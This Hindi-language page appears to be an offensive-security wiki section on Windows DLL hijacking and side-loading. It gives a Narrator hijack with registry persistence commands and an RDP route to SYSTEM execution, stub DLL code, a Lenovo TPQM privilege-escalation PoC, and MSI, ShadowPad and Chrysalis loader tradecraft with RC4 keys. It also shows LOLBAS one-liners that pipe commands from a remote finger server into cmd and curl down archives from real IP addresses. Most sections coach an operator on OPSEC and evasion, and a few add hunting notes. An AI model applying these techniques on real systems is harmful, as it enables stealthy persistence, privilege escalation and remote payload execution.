मुख्य तथ्य
- जाँच पथ (वर्तमान बिल्ड): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US)।
- पुराना पथ (पुराने बिल्ड): `%windir%\System32\speech\engine\tts\msttslocenus.dll`।
- यदि OneCore पथ पर हमलावर-नियंत्रित, लिखने योग्य DLL मौजूद हो, तो वह लोड हो जाती है और `DllMain(DLL_PROCESS_ATTACH)` निष्पादित होता है। किसी एक्सपोर्ट की आवश्यकता नहीं होती।

Procmon से खोज
- फ़िल्टर: `Process Name is Narrator.exe` और `Operation is Load Image` या `CreateFile`।
- Narrator शुरू करें और ऊपर दिए गए पथ को लोड करने के प्रयास पर नज़र रखें।

न्यूनतम DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC मौन
- एक साधारण हाइजैक UI में बोलेगा/हाइलाइट करेगा। शांत रहने के लिए, अटैच होते ही Narrator थ्रेड्स की सूची बनाएँ, मुख्य थ्रेड खोलें (`OpenThread(THREAD_SUSPEND_RESUME)`) और उसे `SuspendThread` करें; अपने थ्रेड में जारी रखें। पूरा कोड PoC में देखें।<sup>[[8]](#references)</sup>

Accessibility कॉन्फ़िगरेशन के ज़रिए ट्रिगर और स्थायित्व
- उपयोगकर्ता संदर्भ (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- ऊपर दिए गए कॉन्फ़िगरेशन के साथ, Narrator शुरू करने पर प्लांट की गई DLL लोड होती है। सुरक्षित डेस्कटॉप (लॉगऑन स्क्रीन) पर, Narrator शुरू करने के लिए CTRL+WIN+ENTER दबाएँ; आपकी DLL सुरक्षित डेस्कटॉप पर SYSTEM के रूप में निष्पादित होती है।

RDP के ज़रिए ट्रिगर किया गया SYSTEM निष्पादन (पार्श्वगत गतिविधि)
- क्लासिक RDP सुरक्षा परत की अनुमति दें: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- होस्ट से RDP करें, लॉगऑन स्क्रीन पर Narrator लॉन्च करने के लिए CTRL+WIN+ENTER दबाएँ; आपकी DLL सुरक्षित डेस्कटॉप पर SYSTEM के रूप में निष्पादित होती है।
- RDP सत्र बंद होते ही निष्पादन रुक जाता है—तुरंत inject/migrate करें।

अपनी Accessibility लाएँ (BYOA)
- आप किसी अंतर्निहित Accessibility Tool (AT) रजिस्ट्री प्रविष्टि (जैसे, CursorIndicator) का क्लोन बना सकते हैं, उसे किसी मनमाने बाइनरी/DLL की ओर इंगित करने के लिए संपादित कर सकते हैं, आयात कर सकते हैं, और फिर `configuration` को उस AT नाम पर सेट कर सकते हैं। इससे Accessibility फ़्रेमवर्क के अंतर्गत मनमाना निष्पादन प्रॉक्सी के ज़रिए होता है।

टिप्पणियाँ
- `%windir%\System32` में लिखने और HKLM मान बदलने के लिए एडमिन अधिकारों की आवश्यकता होती है।
- सारा पेलोड लॉजिक `DLL_PROCESS_ATTACH` में रखा जा सकता है; किसी एक्सपोर्ट की आवश्यकता नहीं है।

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>केस स्टडी: CVE-2025-1729 - TPQMAssistant.exe का उपयोग करके विशेषाधिकार बढ़ाना

यह मामला Lenovo के TrackPoint Quick Menu (`TPQMAssistant.exe`) में **Phantom DLL Hijacking** दर्शाता है, जिसे **CVE-2025-1729** के रूप में ट्रैक किया गया है।<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>भेद्यता का विवरण

- **घटक**: `TPQMAssistant.exe`, जो `C:\ProgramData\Lenovo\TPQM\Assistant\` में स्थित है।
- **शेड्यूल्ड टास्क**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` लॉगऑन किए हुए उपयोगकर्ता के संदर्भ में रोज़ सुबह 9:30 बजे चलता है।
- **डायरेक्टरी अनुमतियाँ**: `CREATOR OWNER` द्वारा लिखने योग्य, जिससे स्थानीय उपयोगकर्ता मनमानी फ़ाइलें डाल सकते हैं।
- **DLL खोज व्यवहार**: पहले अपनी कार्यशील डायरेक्टरी से `hostfxr.dll` लोड करने का प्रयास करता है और यदि वह न मिले तो "NAME NOT FOUND" लॉग करता है, जो स्थानीय डायरेक्टरी को खोज में प्राथमिकता मिलने का संकेत है।

### <span class="translation-source-anchor" id="exploit-implementation"></span>एक्सप्लॉइट का कार्यान्वयन

हमलावर उसी डायरेक्टरी में एक दुर्भावनापूर्ण `hostfxr.dll` स्टब रख सकता है और अनुपलब्ध DLL का लाभ उठाकर उपयोगकर्ता के संदर्भ में कोड निष्पादन हासिल कर सकता है:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>हमले का क्रम

1. एक मानक उपयोगकर्ता के रूप में, `hostfxr.dll` को `C:\ProgramData\Lenovo\TPQM\Assistant\` में डालें।
2. वर्तमान उपयोगकर्ता के संदर्भ में निर्धारित कार्य के सुबह 9:30 बजे चलने की प्रतीक्षा करें।
3. यदि कार्य निष्पादित होने के समय कोई व्यवस्थापक लॉग इन हो, तो दुर्भावनापूर्ण DLL व्यवस्थापक के सत्र में मध्यम अखंडता स्तर पर चलता है।
4. मध्यम अखंडता स्तर से SYSTEM विशेषाधिकारों तक पहुँचने के लिए UAC बायपास तकनीकों को श्रृंखलाबद्ध करें।

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>केस स्टडी: MSI CustomAction ड्रॉपर + हस्ताक्षरित होस्ट के ज़रिए DLL साइड-लोडिंग (wsc_proxy.exe)

खतरा पैदा करने वाले समूह अक्सर MSI-आधारित ड्रॉपर को DLL साइड-लोडिंग के साथ जोड़ते हैं, ताकि पेलोड किसी विश्वसनीय, हस्ताक्षरित प्रक्रिया के अंतर्गत चलाया जा सके।<sup>[[10]](#references)</sup>

श्रृंखला का अवलोकन
- उपयोगकर्ता MSI डाउनलोड करता है। GUI इंस्टॉल के दौरान एक CustomAction चुपचाप चलता है (जैसे, LaunchApplication या VBScript कार्रवाई) और एम्बेड किए गए संसाधनों से अगला चरण फिर से बनाता है।
- ड्रॉपर एक वैध, हस्ताक्षरित EXE और एक दुर्भावनापूर्ण DLL को एक ही डायरेक्टरी में लिखता है (उदाहरण जोड़ी: Avast-हस्ताक्षरित wsc_proxy.exe + हमलावर-नियंत्रित wsc.dll)।
- हस्ताक्षरित EXE शुरू होने पर, Windows का DLL खोज क्रम पहले कार्यशील डायरेक्टरी से wsc.dll लोड करता है और हस्ताक्षरित पैरेंट के अंतर्गत हमलावर का कोड चलाता है (ATT&CK T1574.001)।

MSI विश्लेषण (क्या देखना है)
- CustomAction तालिका:
  - ऐसी प्रविष्टियाँ देखें जो निष्पादन योग्य फ़ाइलें या VBScript चलाती हैं। संदिग्ध पैटर्न का उदाहरण: LaunchApplication, जो पृष्ठभूमि में एम्बेड की गई फ़ाइल चलाता है।
  - Orca (Microsoft Orca.exe) में CustomAction, InstallExecuteSequence और Binary तालिकाओं का निरीक्षण करें।
- MSI CAB में एम्बेड किए गए/विभाजित पेलोड:
  - प्रशासनिक निष्कर्षण: msiexec /a package.msi /qb TARGETDIR=C:\out
  - या lessmsi का उपयोग करें: lessmsi x package.msi C:\out
  - कई छोटे अंशों को खोजें, जिन्हें VBScript CustomAction जोड़कर डिक्रिप्ट करता है। सामान्य प्रक्रिया:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

wsc_proxy.exe के साथ व्यावहारिक साइड-लोडिंग
- इन दो फ़ाइलों को एक ही फ़ोल्डर में रखें:
  - wsc_proxy.exe: वैध हस्ताक्षरित होस्ट (Avast)। यह प्रक्रिया अपनी डायरेक्टरी से नाम के आधार पर wsc.dll लोड करने का प्रयास करती है।
  - wsc.dll: हमलावर का DLL। यदि किसी विशिष्ट एक्सपोर्ट की ज़रूरत नहीं है, तो DllMain पर्याप्त हो सकता है; अन्यथा, एक प्रॉक्सी DLL बनाएँ और DllMain में पेलोड चलाते हुए आवश्यक एक्सपोर्ट को वास्तविक लाइब्रेरी की ओर फ़ॉरवर्ड करें।
- एक न्यूनतम DLL पेलोड बनाएँ:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- एक्सपोर्ट की ज़रूरतों के लिए, फ़ॉरवर्डिंग DLL बनाने हेतु प्रॉक्सी फ़्रेमवर्क (जैसे, DLLirant/Spartacus) का उपयोग करें, जो आपका पेलोड भी चलाता हो।

- यह तकनीक होस्ट बाइनरी द्वारा DLL नाम के समाधान पर निर्भर करती है। यदि होस्ट निरपेक्ष पथों या सुरक्षित लोडिंग फ़्लैग (जैसे, LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories) का उपयोग करता है, तो हाइजैक विफल हो सकता है।
- KnownDLLs, SxS और फ़ॉरवर्ड किए गए एक्सपोर्ट प्राथमिकता को प्रभावित कर सकते हैं; इसलिए होस्ट बाइनरी और एक्सपोर्ट सेट चुनते समय इन्हें ध्यान में रखना आवश्यक है।

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>हस्ताक्षरित त्रिक + एन्क्रिप्टेड पेलोड (ShadowPad केस स्टडी)

Check Point ने बताया कि Ink Dragon, डिस्क पर मुख्य पेलोड को एन्क्रिप्टेड रखते हुए वैध सॉफ़्टवेयर में घुलमिल जाने के लिए **तीन-फ़ाइल वाले त्रिक** का उपयोग करके ShadowPad तैनात करता है:<sup>[[12]](#references)</sup>

1. **हस्ताक्षरित होस्ट EXE** – AMD, Realtek या NVIDIA जैसे विक्रेताओं का दुरुपयोग किया जाता है (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`)। हमलावर Windows बाइनरी जैसा दिखाने के लिए निष्पादन योग्य फ़ाइल का नाम बदल देते हैं (उदाहरण के लिए `conhost.exe`), लेकिन Authenticode हस्ताक्षर वैध बना रहता है।
2. **दुर्भावनापूर्ण लोडर DLL** – अपेक्षित नाम के साथ EXE के बगल में डाली जाती है (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`)। DLL आम तौर पर ScatterBrain फ़्रेमवर्क से अस्पष्ट की गई MFC बाइनरी होती है; इसका एकमात्र काम एन्क्रिप्टेड ब्लॉब का पता लगाना, उसे डिक्रिप्ट करना और ShadowPad को रिफ़्लेक्टिव ढंग से मैप करना है।
3. **एन्क्रिप्टेड पेलोड ब्लॉब** – अक्सर उसी डायरेक्टरी में `<name>.tmp` के रूप में संग्रहीत होता है। डिक्रिप्ट किए गए पेलोड को मेमोरी में मैप करने के बाद, लोडर फॉरेंसिक साक्ष्य मिटाने के लिए TMP फ़ाइल को हटा देता है।

ट्रेडक्राफ़्ट नोट्स:

* हस्ताक्षरित EXE का नाम बदलने से (PE हेडर में मूल `OriginalFileName` को बनाए रखते हुए) यह Windows बाइनरी का रूप धर सकती है, फिर भी विक्रेता का हस्ताक्षर बरकरार रहता है। इसलिए Ink Dragon की तरह `conhost.exe` जैसी दिखने वाली, लेकिन वास्तव में AMD/NVIDIA की यूटिलिटी बाइनरीज़ डालने की रणनीति अपनाएँ।
* चूँकि निष्पादन योग्य फ़ाइल विश्वसनीय बनी रहती है, इसलिए अधिकांश अनुमति-सूची नियंत्रणों को केवल आपकी दुर्भावनापूर्ण DLL का उसके बगल में होना रोकना होता है। लोडर DLL को अनुकूलित करने पर ध्यान दें; हस्ताक्षरित पैरेंट आम तौर पर बिना बदलाव के चल सकती है।
* ShadowPad का डिक्रिप्टर अपेक्षा करता है कि TMP ब्लॉब लोडर के बगल में हो और लिखने योग्य हो, ताकि मैपिंग के बाद वह फ़ाइल को शून्य कर सके। पेलोड लोड होने तक डायरेक्टरी को लिखने योग्य रखें; मेमोरी में आने के बाद OPSEC के लिए TMP फ़ाइल को सुरक्षित रूप से हटाया जा सकता है।

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>संशोधित साइड-लोडिंग होस्ट में एम्बेड किया गया पेलोड

अलग एन्क्रिप्टेड ब्लॉब वाले साइड-लोडिंग लेआउट के विपरीत, इस वैरिएंट में XOR-एन्क्रिप्टेड शेलकोड **संशोधित होस्ट एक्ज़िक्यूटेबल के अंदर** संग्रहीत होता है। जब एक्ज़िक्यूटेबल पास की लोडर DLL को साइड-लोड करता है, तो DLL उस एम्बेडेड चरण को पढ़कर डिक्रिप्ट करती है और मेमोरी में चलाती है। दोनों फ़ाइलें ज़रूरी हैं: संशोधित एक्ज़िक्यूटेबल की जगह बिना संशोधन वाली कॉपी रखने से एम्बेडेड चरण हट जाता है। यह न मानें कि होस्ट का मूल हस्ताक्षर या हैश बरकरार है।<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS स्टेजर + स्टेज्ड आर्काइव साइडलोडिंग चेन (finger → tar/curl → WMI)

ऑपरेटर DLL साइडलोडिंग को LOLBAS के साथ जोड़ते हैं, ताकि डिस्क पर मौजूद एकमात्र कस्टम आर्टिफ़ैक्ट विश्वसनीय EXE के बगल में रखी दुर्भावनापूर्ण DLL हो:<sup>[[1]](#references)</sup>

- **रिमोट कमांड लोडर (Finger):** छिपा हुआ PowerShell `cmd.exe /c` शुरू करता है, Finger सर्वर से कमांड प्राप्त करता है और उन्हें `cmd` तक पाइप करता है:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` TCP/79 से टेक्स्ट प्राप्त करता है; `| cmd` सर्वर के जवाब को चलाता है, जिससे ऑपरेटर सर्वर-साइड पर दूसरे चरण को बदल सकते हैं।

- **अंतर्निहित डाउनलोड/एक्सट्रैक्ट:** किसी सौम्य एक्सटेंशन वाली आर्काइव डाउनलोड करें, उसे अनपैक करें और रैंडम `%LocalAppData%` फ़ोल्डर में साइडलोड लक्ष्य और DLL रखें:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` प्रगति छिपाता है और रीडायरेक्ट का अनुसरण करता है; `tar -xf` Windows के अंतर्निहित tar का उपयोग करता है।

- **WMI/CIM लॉन्च:** EXE को WMI के ज़रिए शुरू करें, ताकि टेलीमेट्री में CIM द्वारा बनाया गया प्रोसेस दिखे, जबकि वह साथ रखी DLL लोड करता है:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - ऐसी बाइनरीज़ के साथ काम करता है जो स्थानीय DLL को प्राथमिकता देती हैं (जैसे, `intelbq.exe`, `nearby_share.exe`); पेलोड (जैसे, Remcos) विश्वसनीय नाम के तहत चलता है।

- **हंटिंग:** जब `/p`, `/m` और `/c` एक साथ दिखाई दें, तो `forfiles` पर अलर्ट करें; एडमिन स्क्रिप्ट के बाहर यह असामान्य है।


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>केस स्टडी: NSIS ड्रॉपर + Bitdefender Submission Wizard साइडलोड (Chrysalis)

Lotus Blossom के एक हालिया घुसपैठ अभियान में, NSIS-पैक्ड ड्रॉपर पहुँचाने के लिए विश्वसनीय अपडेट चेन का दुरुपयोग किया गया। इस ड्रॉपर ने DLL साइडलोड और पूरी तरह मेमोरी में रहने वाले पेलोड तैनात किए।<sup>[[13]](#references)</sup>

ट्रेडक्राफ़्ट का क्रम
- `update.exe` (NSIS), `%AppData%\Bluetooth` बनाता है, उसे **HIDDEN** के रूप में चिह्नित करता है, Bitdefender Submission Wizard का नाम बदला हुआ संस्करण `BluetoothService.exe`, एक दुर्भावनापूर्ण `log.dll` और एक एन्क्रिप्टेड ब्लॉब `BluetoothService` डालता है, फिर EXE लॉन्च करता है।
- होस्ट EXE `log.dll` इम्पोर्ट करता है और `LogInit`/`LogWrite` को कॉल करता है। `LogInit` ब्लॉब को mmap से लोड करता है; `LogWrite` इसे कस्टम LCG-आधारित स्ट्रीम से डिक्रिप्ट करता है (कॉन्स्टेंट **0x19660D** / **0x3C6EF35F**, कुंजी सामग्री पहले के हैश से व्युत्पन्न), बफ़र को प्लेनटेक्स्ट शेलकोड से अधिलेखित करता है, अस्थायी डेटा मुक्त करता है और उस पर जंप करता है।
- IAT से बचने के लिए, लोडर **FNV-1a आधार 0x811C9DC5 + प्राइम 0x1000193** का उपयोग करके एक्सपोर्ट नामों का हैश बनाकर API resolve करता है, फिर Murmur-शैली का avalanche (**0x85EBCA6B**) लागू करता है और salted लक्ष्य हैश से तुलना करता है।

मुख्य शेलकोड (Chrysalis)
- पाँच पास में कुंजी `gQ2JR&9;` के साथ add/XOR/sub दोहराकर PE-जैसे मुख्य मॉड्यूल को डिक्रिप्ट करता है, फिर इम्पोर्ट resolve करने के लिए `Kernel32.dll` → `GetProcAddress` को डायनामिक रूप से लोड करता है।
- रनटाइम पर हर कैरेक्टर पर bit-rotate/XOR ट्रांसफ़ॉर्म लागू करके DLL नाम की स्ट्रिंग्स फिर से बनाता है, फिर `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32` लोड करता है।
- एक दूसरा resolver **PEB → InMemoryOrderModuleList** को traverses करता है, हर एक्सपोर्ट टेबल को 4-बाइट ब्लॉक में Murmur-शैली के mixing के साथ parse करता है और हैश न मिलने पर ही `GetProcAddress` का सहारा लेता है।

एम्बेडेड कॉन्फ़िगरेशन और C2
- कॉन्फ़िगरेशन ड्रॉप की गई `BluetoothService` फ़ाइल के भीतर **ऑफ़सेट 0x30808** पर रहता है (आकार **0x980**) और इसे कुंजी `qwhvb^435h&*7` से RC4-डिक्रिप्ट करने पर C2 URL और User-Agent सामने आते हैं।
- बीकन डॉट-डिलिमिटेड होस्ट प्रोफ़ाइल बनाते हैं, टैग `4Q` आगे जोड़ते हैं, फिर HTTPS पर `HttpSendRequestA` से भेजने से पहले कुंजी `vAuig34%^325hGV` से RC4-एन्क्रिप्ट करते हैं। जवाब RC4-डिक्रिप्ट किए जाते हैं और टैग स्विच के अनुसार भेजे जाते हैं (`4T` शेल, `4V` प्रोसेस निष्पादन, `4W/4X` फ़ाइल लेखन, `4Y` पढ़ना/डेटा बाहर भेजना, `4\\` अनइंस्टॉल, `4` ड्राइव/फ़ाइल एन्यूमरेशन + खंडित ट्रांसफ़र के मामले)।
- निष्पादन मोड CLI आर्ग्युमेंट से नियंत्रित होता है: कोई आर्ग्युमेंट नहीं = `-i` की ओर संकेत करते हुए स्थायित्व इंस्टॉल करना (service/Run key); `-i` स्वयं को `-k` के साथ फिर से लॉन्च करता है; `-k` इंस्टॉल को छोड़कर पेलोड चलाता है।

देखा गया वैकल्पिक लोडर
- उसी घुसपैठ में Tiny C Compiler ड्रॉप किया गया और `C:\ProgramData\USOShared\` से `svchost.exe -nostdlib -run conf.c` चलाया गया, जिसके साथ `libtcc.dll` भी था। हमलावर द्वारा दिया गया C स्रोत शेलकोड एम्बेड करता था, उसे कंपाइल करता था और PE फ़ाइल को डिस्क पर लिखे बिना मेमोरी में चलाता था। इसे इस तरह दोहराएँ:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- TCC-आधारित इस compile-and-run चरण ने रनटाइम पर `Wininet.dll` इम्पोर्ट किया और हार्डकोड किए गए URL से दूसरे चरण का शेलकोड प्राप्त किया, जिससे ऐसा लचीला लोडर मिला जो कंपाइलर रन का रूप धारण करता है।

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>एक्सपोर्ट प्रॉक्सीइंग और होस्ट थ्रेड पार्किंग के साथ हस्ताक्षरित होस्ट की साइडलोडिंग

कुछ DLL साइडलोडिंग चेन **स्थिरता इंजीनियरिंग** जोड़ती हैं, ताकि वैध होस्ट बाद के चरणों को सही ढंग से लोड करने तक चलता रहे, न कि दुर्भावनापूर्ण DLL लोड होने के बाद क्रैश हो जाए।<sup>[[11]](#references)</sup>

देखा गया पैटर्न
- अपेक्षित निर्भरता नाम, जैसे `version.dll`, का उपयोग करके किसी भरोसेमंद EXE को दुर्भावनापूर्ण DLL के साथ उसी फ़ोल्डर में रखें।
- दुर्भावनापूर्ण DLL **हर अपेक्षित एक्सपोर्ट को प्रॉक्सी करता है** और उसे असली सिस्टम DLL (उदाहरण के लिए `%SystemRoot%\\System32\\version.dll`) पर भेजता है, ताकि इम्पोर्ट resolve होता रहे और होस्ट प्रोसेस काम करता रहे।
- लोड होने के बाद, दुर्भावनापूर्ण DLL **होस्ट के एंट्री पॉइंट को पैच करता है** , ताकि मुख्य थ्रेड प्रोसेस से बाहर निकलने या उसे समाप्त करने वाले कोड पथ चलाने के बजाय अनंत `Sleep` लूप में चला जाए।
- एक नया थ्रेड असली दुर्भावनापूर्ण काम करता है: अगले चरण के DLL नाम या पथ को डिक्रिप्ट करता है (RC4/XOR आम हैं), फिर उसे `LoadLibrary` से लॉन्च करता है।

यह क्यों महत्वपूर्ण है
- सामान्य DLL प्रॉक्सीइंग API संगतता बनाए रखती है, लेकिन यह सुनिश्चित नहीं करती कि होस्ट बाद के चरणों के लिए पर्याप्त समय तक चलता रहे।
- मुख्य थ्रेड को `Sleep(INFINITE)` में रोकना, लोडर द्वारा वर्कर थ्रेड में डिक्रिप्शन, स्टेजिंग या नेटवर्क बूटस्ट्रैप करने के दौरान हस्ताक्षरित प्रोसेस को मेमोरी में बनाए रखने का एक सरल तरीका है।
- केवल किसी संदिग्ध `DllMain` की तलाश करने से यह पैटर्न छूट सकता है, यदि दिलचस्प गतिविधि होस्ट एंट्री पॉइंट को पैच किए जाने और द्वितीयक थ्रेड शुरू होने के बाद होती है।

न्यूनतम कार्यप्रवाह
1. हस्ताक्षरित होस्ट EXE की प्रतिलिपि बनाएँ और पता लगाएँ कि यह स्थानीय डायरेक्टरी से कौन-सी DLL लोड करता है।
2. समान फ़ंक्शन एक्सपोर्ट करने और उन्हें वैध DLL तक फ़ॉरवर्ड करने वाली प्रॉक्सी DLL बनाएँ।
3. `DllMain(DLL_PROCESS_ATTACH)` में एक वर्कर थ्रेड बनाएँ।
4. उस थ्रेड से, होस्ट के एंट्री पॉइंट या मुख्य थ्रेड की स्टार्ट रूटीन को पैच करें, ताकि वह `Sleep` पर लूप करे।
5. अगले चरण के DLL नाम/कॉन्फ़िगरेशन को डिक्रिप्ट करें और `LoadLibrary` को कॉल करें या पेलोड को मैन्युअल रूप से मैप करें।

रक्षात्मक जाँच-बिंदु
- हस्ताक्षरित प्रोसेस `version.dll` या ऐसी ही आम लाइब्रेरी को `System32` के बजाय अपनी एप्लिकेशन डायरेक्टरी से लोड कर रहे हों।
- इमेज लोड होने के तुरंत बाद प्रोसेस के एंट्री पॉइंट पर मेमोरी पैच, विशेष रूप से वे जंप/कॉल जो `Sleep`/`SleepEx` पर रीडायरेक्ट किए गए हों।
- प्रॉक्सी DLL द्वारा बनाए गए ऐसे थ्रेड जो डिक्रिप्ट किए गए नाम वाली दूसरी DLL पर तुरंत `LoadLibrary` कॉल करते हैं।
- पूरे एक्सपोर्ट वाली प्रॉक्सी DLL, वेंडर के एक्ज़ीक्यूटेबल के पास, लिखने योग्य स्टेजिंग डायरेक्टरी में रखी गई हों, जैसे `ProgramData`, `%TEMP%` या अनपैक किए गए आर्काइव के पाथ।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Red Canary – Intelligence Insights: जनवरी 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - TPQMAssistant.exe का उपयोग करके विशेषाधिकार बढ़ाना](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM सहायक UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL हाइजैकिंग](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows में DLL हाइजैकिंग। C का सरल उदाहरण।](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore ने यूरोप को निशाना बनाने वाला नया मैलवेयर तैनात किया](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: जब DLL हाइजैकिंग का सामना Windows हेल्पर्स से होता है](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [सिसइंटरनल्स प्रोसेस मॉनिटर](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – डिजिटल हमशक्ल: Gh0st RAT वितरित करने वाले विकसित होते प्रतिरूपण अभियानों की संरचना](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – मिलते-जुलते हित: दक्षिण-पूर्व एशियाई सरकार को निशाना बनाने वाले खतरा समूहों का विश्लेषण](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [चेक पॉइंट रिसर्च – इंक ड्रैगन के अंदर: रिले नेटवर्क और गुप्त आक्रामक अभियान की आंतरिक कार्यप्रणाली का खुलासा](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [रैपिड7 – क्राइसैलिस बैकडोर: लोटस ब्लॉसम के टूलकिट का गहन विश्लेषण](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL हाइजैक चेन](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [यूनिट 42 – ईरानी APT स्क्रीनिंग सर्पेन्स के 2026 जासूसी अभियानों पर नज़र](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [माइक्रोसॉफ्ट लर्न – `<appDomainManagerAssembly>` एलिमेंट](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [माइक्रोसॉफ्ट लर्न – `<appDomainManagerType>` एलिमेंट](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [माइक्रोसॉफ्ट लर्न – `<probing>` एलिमेंट](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [माइक्रोसॉफ्ट लर्न – `<bypassTrustedAppStrongNames>` एलिमेंट](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [माइक्रोसॉफ्ट लर्न – `<publisherPolicy>` एलिमेंट](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [माइक्रोसॉफ्ट लर्न – `<requiredRuntime>` एलिमेंट](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [चेक पॉइंट रिसर्च – तेज़ और उग्र: ईरानी संघर्ष के दौरान निंबस मैन्टिकोर के अभियान](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [माइक्रोसॉफ्ट लर्न – टास्क ऐक्शन्स](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [यूनिट 42 – CL-STA-1062 ने दक्षिण-पूर्व एशियाई सरकारों और महत्वपूर्ण बुनियादी ढाँचे को निशाना बनाया](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [इलास्टिक सिक्योरिटी लैब्स – इलास्टिक डिफेंड 9.5.0 के साथ Windows DLL सर्च-ऑर्डर हाइजैकिंग का पुनर्निर्माण और पता लगाना](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
